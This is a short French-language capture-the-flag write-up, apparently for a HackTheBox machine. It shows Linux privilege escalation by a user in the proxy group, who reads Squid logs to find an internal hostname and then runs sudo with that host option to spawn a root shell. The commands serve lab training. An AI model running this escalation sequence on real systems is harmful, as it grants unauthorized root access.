---
icon: users
---

# Groupe utilisateur (proxy) - Élévation de privilèges Linux

### Abus du groupe Proxy et Hostnames

En auditant les groupes de l'utilisateur, nous voyons que nous appartenons au groupe proxy. Nous recherchons les fichiers associés :

<figure><img src="../../.gitbook/assets/image (61).png" alt=""><figcaption></figcaption></figure>

En examinant les logs de Squid (`/var/log/squid/access.log.1`)

```bash
find / -group proxy 2>/dev/null
```

<figure><img src="../../.gitbook/assets/image (62).png" alt=""><figcaption></figcaption></figure>

Nous découvrons un sous-domaine interne : `offramp.expressway.htb`.

```bash
cat /var/log/squid/access.log.1 | grep httpp
```

<figure><img src="../../.gitbook/assets/image (63).png" alt=""><figcaption></figcaption></figure>

En vérifiant les politiques sudo pour ce domaine spécifique, nous découvrons que nous avons des permissions totales :

```bash
sudo -h offramp.expressway.htb -l
```

Résultat : Nous pouvons exécuter n'importe quelle commande en tant que root dans ce contexte d'hôte.

<figure><img src="../../.gitbook/assets/image (66).png" alt=""><figcaption></figcaption></figure>

**Exécution finale pour Root :**

```bash
sudo -h offramp.expressway.htb /bin/bash
```

<figure><img src="../../.gitbook/assets/image (67).png" alt=""><figcaption></figcaption></figure>
